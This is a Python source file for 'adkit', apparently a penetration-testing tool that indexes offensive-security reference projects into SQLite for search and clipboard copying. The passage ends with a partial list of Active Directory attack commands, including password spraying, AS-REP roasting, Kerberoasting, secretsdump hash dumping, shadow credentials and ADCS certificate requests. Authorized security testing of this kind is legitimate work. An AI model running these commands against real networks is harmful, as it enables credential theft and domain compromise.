#!/usr/bin/env python3
"""adkit - one offline reference for Unix privesc, Windows LOLBAS and Active Directory tradecraft.

Aggregates upstream projects into one local SQLite index:

  * GTFOBins  (github.com/GTFOBins/GTFOBins.github.io)  - Unix binary abuse
  * LOLBAS    (github.com/LOLBAS-Project/LOLBAS)        - Windows living-off-the-land binaries
  * WADComs   (github.com/WADComs/WADComs.github.io)    - AD / Windows attack commands
  * HackTricks, PayloadsAllTheThings, InternalAllTheThings,
    The Hacker Recipes                                 - methodology and cheat sheets

Everything runs locally after `build`. Use it on hosts and networks you are
authorized to test.
"""
from __future__ import annotations

import argparse
import json
import os
import re
import shlex
import shutil
import socket
import sqlite3
import subprocess
import sys
import tempfile
from dataclasses import dataclass, field
from datetime import datetime, timezone
from pathlib import Path

try:
    import yaml
except ImportError:  # pragma: no cover
    sys.exit("adkit needs PyYAML:  python3 -m pip install --user pyyaml")

BASE = Path(__file__).resolve().parent
SRC = BASE / "sources"
DB = BASE / "data" / "adkit.db"

REPOS = {
    "gtfobins": "https://github.com/GTFOBins/GTFOBins.github.io.git",
    "lolbas": "https://github.com/LOLBAS-Project/LOLBAS.git",
    "wadcoms": "https://github.com/WADComs/WADComs.github.io.git",
    "hacktricks": "https://github.com/hacktricks-wiki/hacktricks.git",
    "payloads": "https://github.com/swisskyrepo/PayloadsAllTheThings.git",
    "internal": "https://github.com/swisskyrepo/InternalAllTheThings.git",
    "hackerrecipes": "https://github.com/The-Hacker-Recipes/The-Hacker-Recipes.git",
}

# repos where only a content subdirectory is wanted (keeps the images out)
SPARSE = {"hacktricks": ("src",), "hackerrecipes": ("docs/src",)}

# helper tooling cloned next to the index sources but never indexed
TOOL_REPOS = {
    "pkinit": "https://github.com/dirkjanm/PKINITtools.git",
}

# Markdown sources: repo, content dir, URL slug
MD_SOURCES = {
    "hacktricks": ("hacktricks-wiki/hacktricks", "src"),
    "payloads": ("swisskyrepo/PayloadsAllTheThings", "."),
    "internal": ("swisskyrepo/InternalAllTheThings", "docs"),
    "hackerrecipes": ("The-Hacker-Recipes/The-Hacker-Recipes", "docs/src"),
}

SCHEMA = """
CREATE TABLE entries (
    id INTEGER PRIMARY KEY,
    source TEXT NOT NULL,
    name TEXT NOT NULL,
    platform TEXT DEFAULT '',
    description TEXT DEFAULT '',
    meta TEXT DEFAULT '{}'
);
CREATE TABLE techniques (
    id INTEGER PRIMARY KEY,
    entry_id INTEGER NOT NULL REFERENCES entries(id),
    kind TEXT DEFAULT '',
    command TEXT DEFAULT '',
    notes TEXT DEFAULT '',
    contexts TEXT DEFAULT '',
    mitre TEXT DEFAULT '',
    variants TEXT DEFAULT '{}'
);
CREATE VIRTUAL TABLE fts USING fts5(source, name, body);
CREATE TABLE facets (
    fkind TEXT NOT NULL,
    key TEXT NOT NULL,
    label TEXT DEFAULT '',
    description TEXT DEFAULT ''
);
CREATE TABLE meta (key TEXT PRIMARY KEY, value TEXT);
CREATE INDEX idx_entries_name ON entries(name COLLATE NOCASE);
CREATE INDEX idx_tech_entry ON techniques(entry_id);
"""


@dataclass
class Technique:
    kind: str = ""
    command: str = ""
    notes: str = ""
    contexts: str = ""
    mitre: str = ""
    variants: dict = field(default_factory=dict)


@dataclass
class Entry:
    source: str
    name: str
    platform: str = ""
    description: str = ""
    meta: dict = field(default_factory=dict)
    techs: list = field(default_factory=list)


# --------------------------------------------------------------------------- utils


def as_list(value):
    if value is None:
        return []
    if isinstance(value, (list, tuple)):
        return [str(v).strip() for v in value if str(v).strip()]
    return [str(value).strip()]


def split_frontmatter(text: str):
    """Split a `---...---`/`---...\u2026` YAML frontmatter block from its body."""
    lines = text.splitlines()
    if not lines or lines[0].strip() != "---":
        return {}, text
    for i in range(1, len(lines)):
        if lines[i].strip() in ("---", "..."):
            try:
                data = yaml.safe_load("\n".join(lines[1:i])) or {}
            except yaml.YAMLError:
                return {}, text
            return (data if isinstance(data, dict) else {}), "\n".join(lines[i + 1:])
    return {}, text


def clip(text: str, width: int = 120) -> str:
    flat = " ".join((text or "").split())
    return flat if len(flat) <= width else flat[: width - 1] + "\u2026"


def git_rev(path: Path) -> str:
    try:
        out = subprocess.run(
            ["git", "-C", str(path), "rev-parse", "--short", "HEAD"],
            capture_output=True, text=True, timeout=10,
        )
        return out.stdout.strip() or "unknown"
    except (OSError, subprocess.SubprocessError):
        return "unknown"


def git_branch(path: Path) -> str:
    try:
        out = subprocess.run(
            ["git", "-C", str(path), "rev-parse", "--abbrev-ref", "HEAD"],
            capture_output=True, text=True, timeout=10,
        )
        return out.stdout.strip() or "master"
    except (OSError, subprocess.SubprocessError):
        return "master"


# --------------------------------------------------------------------------- sources


def load_gtfobins(root: Path):
    functions_file = root / "_data" / "functions.yml"
    mitre = {}
    if functions_file.exists():
        for fn, spec in (yaml.safe_load(functions_file.read_text()) or {}).items():
            if isinstance(spec, dict):
                mitre[fn] = ", ".join(as_list(spec.get("mitre")))

    entries = []
    for path in sorted((root / "_gtfobins").iterdir()):
        if not path.is_file():
            continue
        data, _ = split_frontmatter(path.read_text(errors="replace"))
        techs = []
        for fn, items in (data.get("functions") or {}).items():
            for item in items or []:
                if not isinstance(item, dict):
                    continue
                contexts = item.get("contexts") or {}
                variants = {
                    ctx: spec["code"]
                    for ctx, spec in contexts.items()
                    if isinstance(spec, dict) and spec.get("code")
                }
                notes = []
                if item.get("comment"):
                    notes.append(str(item["comment"]).strip())
                if item.get("version"):
                    notes.append("version: " + str(item["version"]).strip())
                if item.get("from"):
                    notes.append("via: " + str(item["from"]).strip())
                caps = contexts.get("capabilities")
                if isinstance(caps, dict) and caps.get("list"):
                    notes.append("capabilities: " + ", ".join(as_list(caps.get("list"))))
                techs.append(Technique(
                    kind=fn,
                    command=str(item.get("code") or "").strip(),
                    notes=" ".join(notes),
                    contexts=", ".join(contexts.keys()),
                    mitre=mitre.get(fn, ""),
                    variants={k: str(v).strip() for k, v in variants.items()},
                ))
        entries.append(Entry(
            source="gtfobins",
            name=path.name,
            platform="linux",
            description=str(data.get("comment") or "").strip(),
            meta={
                "url": f"https://gtfobins.github.io/gtfobins/{path.name}/",
                "aliases": as_list(data.get("alias")),
            },
            techs=techs,
        ))
    return entries


def load_lolbas(root: Path):
    entries = []
    for path in sorted((root / "yml").rglob("*.yml")):
        try:
            data = yaml.safe_load(path.read_text(errors="replace"))
        except yaml.YAMLError as exc:
            print(f"  ! skipped {path.name}: {exc}", file=sys.stderr)
            continue
        if not isinstance(data, dict):
            continue
        name = str(data.get("Name") or path.stem)
        techs, paths, oses, mitre_ids = [], [], [], []
        for cmd in data.get("Commands") or []:
            if not isinstance(cmd, dict):
                continue
            oses.extend(as_list(cmd.get("OperatingSystem")))
            mitre_ids.extend(as_list(cmd.get("MitreID")))
            techs.append(Technique(
                kind=str(cmd.get("Category") or ""),
                command=str(cmd.get("Command") or "").strip(),
                notes=" ".join(filter(None, [
                    str(cmd.get("Description") or "").strip(),
                    f"usecase: {cmd['Usecase']}" if cmd.get("Usecase") else "",
                    f"privileges: {cmd['Privileges']}" if cmd.get("Privileges") else "",
                    f"os: {cmd['OperatingSystem']}" if cmd.get("OperatingSystem") else "",
                ])),
                contexts=str(cmd.get("Privileges") or ""),
                mitre=str(cmd.get("MitreID") or ""),
            ))
        for item in data.get("Full_Path") or []:
            if isinstance(item, dict) and item.get("Path"):
                paths.append(str(item["Path"]))
        parent = path.parent.name
        slug = path.stem
        url = (f"https://lolbas-project.github.io/lolbas/{parent}/{slug}/"
               if parent == "Binaries" else "https://lolbas-project.github.io/")
        entries.append(Entry(
            source="lolbas",
            name=name,
            platform="windows",
            description=str(data.get("Description") or "").strip(),
            meta={
                "url": url,
                "paths": paths,
                "os": sorted(set(oses)),
                "mitre": sorted(set(mitre_ids)),
                "repo_path": str(path.relative_to(root)),
            },
            techs=techs,
        ))
    return entries


# markdown docs: index one entry per page, one technique per fenced code block
SKIP_LANGS = {"mermaid", "markdown", "md", "diff", "csv", "json", "html", "css",
              "dockerfile"}
MAX_BLOCK = 3000
MAX_TECHS = 60
HEADING_RE = re.compile(r"^(#{1,6})\s+(.+?)\s*$")
# mkdocs-material tab labels ("=== UNIX-like") group the commands that follow
TAB_RE = re.compile(r"^===\s+(.+?)\s*$")


def load_markdown(root: Path, source: str) -> list:
    repo, content_root = MD_SOURCES[source]
    base = root / content_root
    branch = git_branch(root)
    entries = []
    for path in sorted(base.rglob("*.md")):
        rel = path.relative_to(base)
        if any(part.startswith(".") for part in rel.parts):
            continue
        front, body = split_frontmatter(path.read_text(errors="replace"))
        desc = str(front.get("description") or "").strip()
        if desc.upper().startswith(("MITRE", "HTTP")) or len(desc) < 12:
            desc = ""
        lines = body.splitlines()
        title, description, current = "", desc, "notes"
        techs, i = [], 0
        while i < len(lines):
            line = lines[i]
            if line.startswith("```"):
                lang = line[3:].strip().lower()
                buf, i = [], i + 1
                while i < len(lines) and not lines[i].startswith("```"):
                    buf.append(lines[i])
                    i += 1
                i += 1
                code = "\n".join(buf).strip("\n")
                if (code and lang not in SKIP_LANGS and len(code) <= MAX_BLOCK
                        and len(techs) < MAX_TECHS):
                    techs.append(Technique(kind=current, command=code))
                continue
            heading = HEADING_RE.match(line)
            if heading:
                if len(heading.group(1)) == 1 and not title:
                    title = heading.group(2)
                current = heading.group(2)
            elif TAB_RE.match(line):
                current = TAB_RE.match(line).group(1)
            elif not description and line.strip():
                clean = line.strip()
                if not clean.startswith(("{{", ">", "|", "---", "<", "*", "!", "[")):
                    description = clean
            i += 1

        if not techs:
            continue
        name = (title or path.stem)[:90]
        where = str(rel).lower()
        platform = "windows" if ("windows" in where or "active-directory" in where) \
            else "linux" if "linux" in where else ""
        parts = [content_root] if content_root != "." else []
        parts.append(str(rel))
        entries.append(Entry(
            source=source,
            name=name,
            platform=platform,
            description=description[:600],
            meta={
                "url": f"https://github.com/{repo}/blob/{branch}/" + "/".join(parts),
                "path": str(rel),
            },
            techs=techs,
        ))
    return entries


def load_hacktricks(root: Path):
    return load_markdown(root, "hacktricks")


def load_payloads(root: Path):
    return load_markdown(root, "payloads")


def load_internal(root: Path):
    return load_markdown(root, "internal")


def load_hackerrecipes(root: Path):
    return load_markdown(root, "hackerrecipes")


def load_wadcoms(root: Path):
    facets = []
    for fkind, filename in (
        ("items", "items.yml"),
        ("services", "services.yml"),
        ("attacks", "attack_types.yml"),
    ):
        path = root / "_data" / filename
        if not path.exists():
            continue
        for key, spec in (yaml.safe_load(path.read_text(errors="replace")) or {}).items():
            if isinstance(spec, dict):
                facets.append((fkind, key, spec.get("label") or key,
                               str(spec.get("description") or "").strip()))

    entries = []
    for path in sorted((root / "_wadcoms").glob("*.md")):
        data, _ = split_frontmatter(path.read_text(errors="replace"))
        items = as_list(data.get("items"))
        services = as_list(data.get("services"))
        attacks = as_list(data.get("attack_types"))
        oses = as_list(data.get("OS"))
        refs = as_list(data.get("references"))
        entries.append(Entry(
            source="wadcoms",
            name=path.stem,
            platform=",".join(oses),
            description=str(data.get("description") or "").strip(),
            meta={
                "url": f"https://wadcoms.github.io/wadcoms/{path.stem}/",
                "items": items,
                "services": services,
                "attacks": attacks,
                "os": oses,
                "references": refs,
            },
            techs=[Technique(
                kind=", ".join(attacks) or "reference",
                command=str(data.get("command") or "").strip(),
            )],
        ))
    return entries, facets


# --------------------------------------------------------------------------- build


def ensure_sources(refresh: bool):
    SRC.mkdir(parents=True, exist_ok=True)
    for key, url in REPOS.items():
        dest = SRC / key
        if (dest / ".git").exists():
            if refresh:
                print(f"  updating {key}")
                subprocess.run(["git", "-C", str(dest), "pull", "--ff-only", "-q"],
                               check=False, timeout=300)
        else:
            print(f"  cloning {key}")
            cmd = ["git", "clone", "--depth", "1", "-q"]
            if key in SPARSE:
                cmd += ["--filter=blob:none", "--sparse"]
            cmd += [url, str(dest)]
            subprocess.run(cmd, check=True, timeout=600)
            if key in SPARSE:
                subprocess.run(["git", "-C", str(dest), "sparse-checkout", "set",
                                *SPARSE[key]], check=False, timeout=180)

    for key, url in TOOL_REPOS.items():
        dest = SRC / key
        if not (dest / ".git").exists():
            print(f"  cloning {key}")
            subprocess.run(["git", "clone", "--depth", "1", "-q", url, str(dest)],
                           check=False, timeout=300)


def load_shim(name: str, loader):
    root = SRC / name
    if not root.exists():
        raise SystemExit(f"missing source {root} — run: python3 {Path(__file__).name} build")
    return loader(root)


def build_index(refresh: bool = False) -> None:
    ensure_sources(refresh)
    DB.parent.mkdir(parents=True, exist_ok=True)
    if DB.exists():
        DB.unlink()
    conn = sqlite3.connect(DB)
    conn.executescript(SCHEMA)

    print("  parsing sources")
    gtfobins = load_shim("gtfobins", load_gtfobins)
    lolbas = load_shim("lolbas", load_lolbas)
    wadcoms, facets = load_shim("wadcoms", load_wadcoms)
    hacktricks = load_shim("hacktricks", load_hacktricks)
    payloads = load_shim("payloads", load_payloads)
    internal = load_shim("internal", load_internal)
    hackerrecipes = load_shim("hackerrecipes", load_hackerrecipes)

    counts = {}
    for entry in (gtfobins + lolbas + wadcoms + hacktricks + payloads + internal
                  + hackerrecipes):
        cur = conn.execute(
            "INSERT INTO entries(source, name, platform, description, meta) VALUES (?,?,?,?,?)",
            (entry.source, entry.name, entry.platform, entry.description,
             json.dumps(entry.meta)),
        )
        eid = cur.lastrowid
        counts[entry.source] = counts.get(entry.source, 0) + 1
        for tech in entry.techs:
            conn.execute(
                "INSERT INTO techniques(entry_id, kind, command, notes, contexts, mitre, variants)"
                " VALUES (?,?,?,?,?,?,?)",
                (eid, tech.kind, tech.command, tech.notes, tech.contexts, tech.mitre,
                 json.dumps(tech.variants)),
            )
        body = "\n".join([entry.description] + [t.command + " " + t.notes + " " + t.kind
                                                for t in entry.techs])
        conn.execute("INSERT INTO fts(rowid, source, name, body) VALUES (?,?,?,?)",
                     (eid, entry.source, entry.name, body[:20000]))

    conn.executemany("INSERT INTO facets(fkind, key, label, description) VALUES (?,?,?,?)",
                     facets)
    conn.executemany("INSERT INTO meta(key, value) VALUES (?,?)", [
        ("built_at", datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M UTC")),
        ("commits", json.dumps({k: git_rev(SRC / k) for k in REPOS})),
    ])
    conn.commit()

    total_techs = conn.execute("SELECT COUNT(*) FROM techniques").fetchone()[0]
    conn.close()
    print(f"  indexed {sum(counts.values())} entries / {total_techs} techniques -> {DB}")
    print("  " + "  ".join(f"{k}={v}" for k, v in sorted(counts.items())))


# --------------------------------------------------------------------------- queries


def connect():
    if not DB.exists():
        raise SystemExit(f"no index at {DB} — run: python3 {Path(__file__).name} build")
    conn = sqlite3.connect(DB)
    conn.row_factory = sqlite3.Row
    return conn


TOKEN = re.compile(r"[A-Za-z0-9_]+")


def fts_query(text: str):
    tokens = TOKEN.findall(text or "")
    if not tokens:
        return None
    return " AND ".join(f'"{tok}"*' for tok in tokens)


def fetch(conn, query=None):
    rows = []
    if query:
        fq = fts_query(query)
        if fq:
            try:
                rows = conn.execute(
                    "SELECT e.* FROM fts JOIN entries e ON e.id = fts.rowid"
                    " WHERE fts MATCH ? ORDER BY rank",
                    (fq,),
                ).fetchall()
            except sqlite3.OperationalError:
                rows = []
        if not rows:
            like = f"%{query}%"
            rows = conn.execute(
                "SELECT DISTINCT e.* FROM entries e LEFT JOIN techniques t ON t.entry_id = e.id"
                " WHERE e.name LIKE ? OR e.description LIKE ? OR t.command LIKE ?"
                " ORDER BY e.source, e.name",
                (like, like, like),
            ).fetchall()
    else:
        rows = conn.execute("SELECT * FROM entries ORDER BY source, name").fetchall()
    return rows


def techs_for(conn, eid):
    return conn.execute(
        "SELECT * FROM techniques WHERE entry_id = ? ORDER BY id", (eid,)
    ).fetchall()


# --------------------------------------------------------------------------- interactive


def clipboard_command():
    for cmd in (
        ["wl-copy"],
        ["xclip", "-selection", "clipboard"],
        ["xsel", "--clipboard", "--input"],
        ["pbcopy"],
        ["clip.exe"],
    ):
        if shutil.which(cmd[0]):
            return cmd
    return None


IMPPACKET_DIRS = (
    "/usr/share/doc/python3-impacket/examples",
    "/usr/local/share/impacket",
    "/opt/impacket/examples",
    # local tool checkouts (PKINITtools etc.)
    BASE / "sources" / "pkinit",
    BASE / "tools",
)


PY_EXES = ("python", "python3")


def _resolve_segment(seg: str) -> str:
    """Rewrite one shell segment, keeping any `VAR=value` prefixes in front."""
    parts = seg.split()
    i = 0
    while i < len(parts) and re.fullmatch(r"[A-Za-z_][A-Za-z0-9_]*=.*", parts[i]):
        i += 1
    if i >= len(parts) or Path(parts[i]).name not in PY_EXES or len(parts) < i + 2:
        return seg
    script = Path(parts[i + 1]).name
    if not script.endswith(".py") or shutil.which(script):
        return seg
    rest = parts[i + 2:]
    wrapper = shutil.which("impacket-" + script[:-3])
    if wrapper:
        return " ".join([*parts[:i], wrapper, *rest])
    for base in IMPPACKET_DIRS:
        candidate = Path(base) / script
        if candidate.is_file():
            return " ".join([*parts[:i], parts[i], str(candidate), *rest])
    return seg


def resolve_command(cmd: str) -> str:
    """Point `python3 foo.py` at the impacket entry point this host actually has.

    WADComs recipes assume the impacket scripts are on PATH. Kali ships
    `impacket-foo` wrappers and keeps the raw scripts under /usr/share/doc, so
    the literal command fails even though the tool is installed. Handles
    `VAR=value` prefixes and `;`-chained lines (`KRB5CCNAME=x; python3 psexec.py`).
    """
    if "\n" in cmd:
        return cmd
    if ";" not in cmd:
        return _resolve_segment(cmd)
    return "; ".join(_resolve_segment(seg.strip()) for seg in cmd.split(";"))


def split_targets(value: str | None) -> list[str]:
    """Turn `a,b c` (or a repeated flag) into separate endpoints."""
    if not value:
        return []
    items = value if isinstance(value, (list, tuple)) else re.split(r"[,\s]+", str(value))
    return [str(item).strip() for item in items if str(item).strip()]


TEST_DOMAIN_RE = re.compile(r"\btest\.local\b", re.IGNORECASE)
TEST_DC_RE = re.compile(r"\b10\.10\.10\.1\b")


def apply_target(cmd: str, domain: str | None = None, dc: str | None = None,
                 host: str | None = None, fixture: str | None = None) -> str:
    """Swap the WADComs fixtures (test.local, 10.10.10.1) for the lab's values.

    Also fills the DOMAIN/DC/HOST placeholders in the fallback templates.
    `fixture` overrides what the 10.10.10.1 recipe target becomes: remote
    execution lands on `--host`, while `-dc-ip DC` keeps the domain controller.
    """
    if not domain and not dc and not host and not fixture:
        return cmd
    out = cmd
    if domain:
        out = TEST_DOMAIN_RE.sub(domain, out)
        out = out.replace("$DOMAIN", domain)
        out = re.sub(r"\bDOMAIN\b", domain, out)
    if dc:
        out = TEST_DC_RE.sub(fixture or dc, out)
        out = re.sub(r"\bDC\b", dc, out)
    elif fixture:
        out = TEST_DC_RE.sub(fixture, out)
    if host:
        out = re.sub(r"\bHOST\b", host, out)
    return out


def executable_of(cmd: str) -> str:
    """First real executable in a recipe line, skipping comments and env prefixes."""
    parts = cmd.split()
    i = 0
    while i < len(parts) and not parts[i].startswith("#") and "=" in parts[i] \
            and not parts[i].startswith("-"):
        i += 1
    if i >= len(parts) or parts[i].startswith("#"):
        return ""
    return parts[i]


def yank(text: str) -> bool:
    cmd = clipboard_command()
    if not cmd:
        return False
    try:
        subprocess.run(cmd, input=text.encode(), check=True, timeout=10,
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        return True
    except (OSError, subprocess.SubprocessError):
        return False


def fzf_binary() -> str | None:
    local = BASE / "bin" / "fzf"
    if local.is_file() and os.access(local, os.X_OK):
        return str(local)
    return shutil.which("fzf")


def run_fzf(options, lines) -> str | None:
    """Run fzf over `lines`; return the selection, or None if the user aborted."""
    try:
        proc = subprocess.run(
            [fzf_binary() or "fzf", *options], input="\n".join(lines), text=True,
            capture_output=True,
        )
    except FileNotFoundError:
        raise SystemExit("fzf not found \u2014 install it: sudo apt install fzf")
    if proc.returncode != 0:
        return None
    return proc.stdout.strip() or None


def preview_entry(eid: int) -> None:
    conn = connect()
    row = conn.execute("SELECT * FROM entries WHERE id = ?", (eid,)).fetchone()
    if row:
        render(row, techs_for(conn, row["id"]), limit=10 ** 6, verbose=True, resolve=True)


def preview_tech(tid: int) -> None:
    conn = connect()
    row = conn.execute(
        "SELECT t.*, e.name, e.source, e.platform, e.meta AS entry_meta"
        " FROM techniques t JOIN entries e ON e.id = t.entry_id WHERE t.id = ?",
        (tid,),
    ).fetchone()
    if not row:
        return
    print(f"[{row['source']}] {row['name']}  ({row['platform']})\n")
    head = row["kind"] or "technique"
    tags = ", ".join(x for x in (row["contexts"], row["mitre"]) if x)
    print(f"{head}" + (f"  [{tags}]" if tags else "") + "\n")
    for line in resolve_command(row["command"] or "").splitlines():
        print("  " + line)
    for ctx, code in (json.loads(row["variants"] or "{}") or {}).items():
        print(f"\n  {ctx}:")
        for line in resolve_command(code).splitlines():
            print("    " + line)
    if row["notes"]:
        print("\n  # " + row["notes"])
    url = json.loads(row["entry_meta"] or "{}").get("url")
    if url:
        print("\n  " + url)


def has_value(meta, key, wanted):
    values = [str(v).lower() for v in meta.get(key, [])]
    return any(wanted in v for v in values)


def matches(conn, row, args):
    meta = json.loads(row["meta"] or "{}")
    if args.source and row["source"] != args.source:
        return False
    if getattr(args, "platform", None):
        if args.platform.lower() not in (row["platform"] or "").lower():
            return False
    for attr, key in (("have", "items"), ("service", "services"), ("attack", "attacks")):
        wanted = getattr(args, attr, None)
        if wanted and not has_value(meta, key, wanted.lower()):
            return False
    if getattr(args, "kind", None) or getattr(args, "context", None):
        techs = techs_for(conn, row["id"])
        if args.kind and not any(args.kind.lower() in (t["kind"] or "").lower()
                                 for t in techs):
            return False
        if args.context and not any(args.context.lower() in (t["contexts"] or "").lower()
                                    for t in techs):
            return False
    return True


# --------------------------------------------------------------------------- rendering


def render(row, techs, limit=2, verbose=False, resolve=True):
    meta = json.loads(row["meta"] or "{}")
    head = f"[{row['source']}] {row['name']}"
    if row["platform"]:
        head += f"  ({row['platform']})"
    print(head)
    if row["description"]:
        print("  " + clip(row["description"], 400 if verbose else 150))
    extras = []
    if meta.get("items"):
        extras.append("have: " + ", ".join(meta["items"]))
    if meta.get("services"):
        extras.append("services: " + ", ".join(meta["services"]))
    if meta.get("attacks"):
        extras.append("attacks: " + ", ".join(meta["attacks"]))
    if extras:
        print("  " + " | ".join(extras))
    if meta.get("url") and verbose:
        print("  " + meta["url"])
    if meta.get("path") and verbose:
        print("  " + meta["path"])

    shown = 0
    for tech in techs:
        if not tech["command"] and not tech["notes"]:
            continue
        if shown >= limit and not verbose:
            break
        label = tech["kind"] or "technique"
        if "," not in label:
            label = label.replace("-", " ").title()
        tags = []
        if tech["contexts"]:
            tags.append(tech["contexts"])
        if tech["mitre"]:
            tags.append("MITRE " + tech["mitre"])
        print(f"  - {label}" + (f"  [{'; '.join(tags)}]" if tags else ""))
        command = tech["command"] or ""
        if resolve:
            command = resolve_command(command)
        for line in command.splitlines():
            print("      " + line)
        for ctx, code in (json.loads(tech["variants"] or "{}") or {}).items():
            if resolve:
                code = resolve_command(code)
            first, *rest = code.splitlines()
            print(f"      {ctx}: {first}")
            for line in rest:
                print("        " + line)
        if tech["notes"]:
            print("      # " + clip(tech["notes"], 300))
        shown += 1
    if not verbose and len([t for t in techs if t["command"]]) > shown:
        print(f"  \u2026 {len(techs) - shown} more technique(s) — use show <name>")
    print()


def render_ad(row, techs):
    meta = json.loads(row["meta"] or "{}")
    attrs = meta.get("attacks", [])
    print(f"{row['name']}  [{', '.join(attrs) or 'technique'}]  ({row['platform']})")
    if meta.get("items"):
        print(f"  have: {', '.join(meta['items'])}")
    if meta.get("services"):
        print(f"  services: {', '.join(meta['services'])}")
    for tech in techs:
        for line in resolve_command(tech["command"] or "").splitlines():
            print("  $ " + line)
    print()


# --------------------------------------------------------------------------- commands


def cmd_build(args):
    build_index(refresh=args.refresh)


def cmd_search(args):
    conn = connect()
    rows = [r for r in fetch(conn, args.query) if matches(conn, r, args)]
    limit = args.limit
    if args.json:
        print(json.dumps([{
            "source": r["source"], "name": r["name"], "platform": r["platform"],
            "description": r["description"], "meta": json.loads(r["meta"] or "{}"),
        } for r in rows[:limit]], indent=2))
        return
    print(f"{len(rows)} match(es)\n")
    for row in rows[:limit]:
        render(row, techs_for(conn, row["id"]), limit=args.tech_limit)
    if len(rows) > limit:
        print(f"\u2026 {len(rows) - limit} more — raise --limit")


def cmd_show(args):
    conn = connect()
    query = args.name.strip()
    candidates = [query]
    if query.lower().endswith(".exe"):
        candidates.append(query[:-4])
    rows = []
    for cand in candidates:
        rows = conn.execute("SELECT * FROM entries WHERE name = ? COLLATE NOCASE",
                            (cand,)).fetchall()
        if not rows:
            rows = conn.execute("SELECT * FROM entries WHERE name LIKE ? COLLATE NOCASE",
                                (f"%{cand}%",)).fetchall()
        if rows:
            break
    if not rows:
        rows = fetch(conn, query)[:5]
    if not rows:
        raise SystemExit(f"no entry matches {query!r}")

    if args.json:
        payload = []
        for row in rows:
            payload.append({
                "source": row["source"], "name": row["name"],
                "platform": row["platform"], "description": row["description"],
                "meta": json.loads(row["meta"] or "{}"),
                "techniques": [dict(t) for t in techs_for(conn, row["id"])],
            })
        print(json.dumps(payload, indent=2))
        return

    print(f"{len(rows)} entry(ies) for {query!r}\n")
    for row in rows:
        render(row, techs_for(conn, row["id"]), limit=10_000, verbose=True)


def cmd_pick(args):
    """fzf entry browser -> fzf command picker -> clipboard."""
    if not fzf_binary():
        raise SystemExit("fzf not found \u2014 install it: sudo apt install fzf")
    if not sys.stdin.isatty() and not sys.stdout.isatty():
        raise SystemExit("adkit pick needs an interactive terminal")

    conn = connect()
    rows = [r for r in fetch(conn, args.query) if matches(conn, r, args)]
    if not rows:
        raise SystemExit("no matches")

    here = shlex.quote(str(Path(__file__).resolve()))
    py = shlex.quote(sys.executable)
    lines = []
    for row in rows:
        count = conn.execute(
            "SELECT COUNT(*) FROM techniques WHERE entry_id = ? AND command != ''",
            (row["id"],),
        ).fetchone()[0]
        lines.append("\t".join([
            str(row["id"]), row["source"], row["name"], row["platform"] or "-",
            f"{count} cmd" + ("s" if count != 1 else ""),
            clip(row["description"], 110),
        ]))

    picked = run_fzf([
        "--delimiter=\t",
        "--with-nth=2..",
        f"--header={len(rows)} entries  \u2502  enter: choose command  \u2502  esc: quit",
        "--header-first",
        f"--preview={py} {here} _preview {{1}}",
        "--preview-window=right:60%:wrap",
        "--height=90%",
        "--reverse",
    ], lines)
    if not picked:
        return
    eid = int(picked.split("\t", 1)[0])

    techs = [t for t in techs_for(conn, eid) if t["command"]]
    if not techs:
        raise SystemExit("that entry has no documented command")

    chosen = techs[0]
    if len(techs) > 1:
        tlines = [
            "\t".join([
                str(t["id"]),
                t["kind"] or "technique",
                clip(resolve_command(t["command"]).splitlines()[0]
                     if t["command"] else "", 110),
            ])
            for t in techs
        ]
        picked_tech = run_fzf([
            "--delimiter=\t",
            "--with-nth=2,3",
            f"--header={len(techs)} commands  \u2502  enter: copy  \u2502  esc: back",
            "--header-first",
            f"--preview={py} {here} _preview_tech {{1}}",
            "--preview-window=right:60%:wrap",
            "--height=90%",
            "--reverse",
        ], tlines)
        if not picked_tech:
            return
        tid = int(picked_tech.split("\t", 1)[0])
        chosen = next(t for t in techs if t["id"] == tid)

    command = resolve_command(chosen["command"]).rstrip()
    if args.no_copy or not yank(command):
        if not args.no_copy:
            print("# no clipboard tool found \u2014 printing instead", file=sys.stderr)
    else:
        print(f"# copied: {chosen['kind'] or 'technique'}", file=sys.stderr)
    print(command)

    if not args.no_save:
        entry = conn.execute("SELECT name, source FROM entries WHERE id = ?",
                             (eid,)).fetchone()
        append_pick(Path(args.runbook) if args.runbook
                    else BASE / "data" / "runbook.md",
                    entry["name"], entry["source"], chosen["kind"] or "technique",
                    command)


# curated credential ladder: what a credential type lets you reach next.
# each transition names the WADComs recipes that actually perform it, in
# preferred order, plus a fallback command for gaps WADComs does not cover.
NEXT_STEPS = {
    "no_creds": [
        ("Username", "Null/guest SMB and LDAP enumeration, Kerberos user enumeration",
         ["NetExec-Enum-SMB-Null", "enum4linux-ng", "Kerbrute-UserEnum"],
         "netexec smb DC -u '' -p '' --users"),
        ("Password", "AS-REP roast accounts that lack pre-auth, then crack offline",
         ["Rubeus-ASREPRoast", "Impacket-GetNPUsers", "NetExec-LDAP-ASREPRoasting"],
         "python3 GetNPUsers.py DOMAIN/ -dc-ip DC -usersfile users.txt -format hashcat"),
    ],
    "username": [
        ("Password", "Password spraying against the accounts you found",
         ["NetExec-SMB-Password-Spray", "Kerbrute-PasswordSpray"],
         "netexec smb DC -u users.txt -p 'Spring2026!' --continue-on-success"),
        ("Password", "AS-REP roast a targeted user list",
         ["Impacket-GetNPUsers", "Rubeus-ASREPRoast"],
         "python3 GetNPUsers.py DOMAIN/ -dc-ip DC -usersfile users.txt -format hashcat"),
    ],
    "password": [
        ("TGT", "Request a TGT and use the ccache instead of the password",
         ["Impacket-getTGT", "Rubeus-AskTGT"],
         "python3 getTGT.py DOMAIN/user:'PASS' -dc-ip DC"),
        ("TGS", "Kerberoast with the credential, then crack the service ticket offline",
         [],
         "python3 GetUserSPNs.py DOMAIN/user:'PASS' -dc-ip DC -request"),
        ("Hash", "DCSync or secretsdump to pull the NTLM hashes",
         ["Impacket-SecretsDump", "Impacket-SecretsDump-NTDS"],
         "python3 secretsdump.py DOMAIN/user:'PASS'@DC -just-dc"),
        ("Hash", "Shadow credentials: plant a Key Credential on a writable account "
                   "and recover its NT hash",
         [],
         "certipy shadow auto -u DOMAIN/user -p 'PASS' -dc-ip DC -account TARGET"),
        ("PFX", "ADCS: request a certificate from a vulnerable template (ESC1/ESC4)",
         [],
         "certipy req -u DOMAIN/user -p 'PASS' -dc-ip DC -target CA_IP "
         "-ca CA_NAME -template TEMPLATE"),
        ("Shell", "Remote execution with the plaintext credential",
         ["Impacket-PsExec", "Impacket-WMIExec", "Evil-WinRM"],
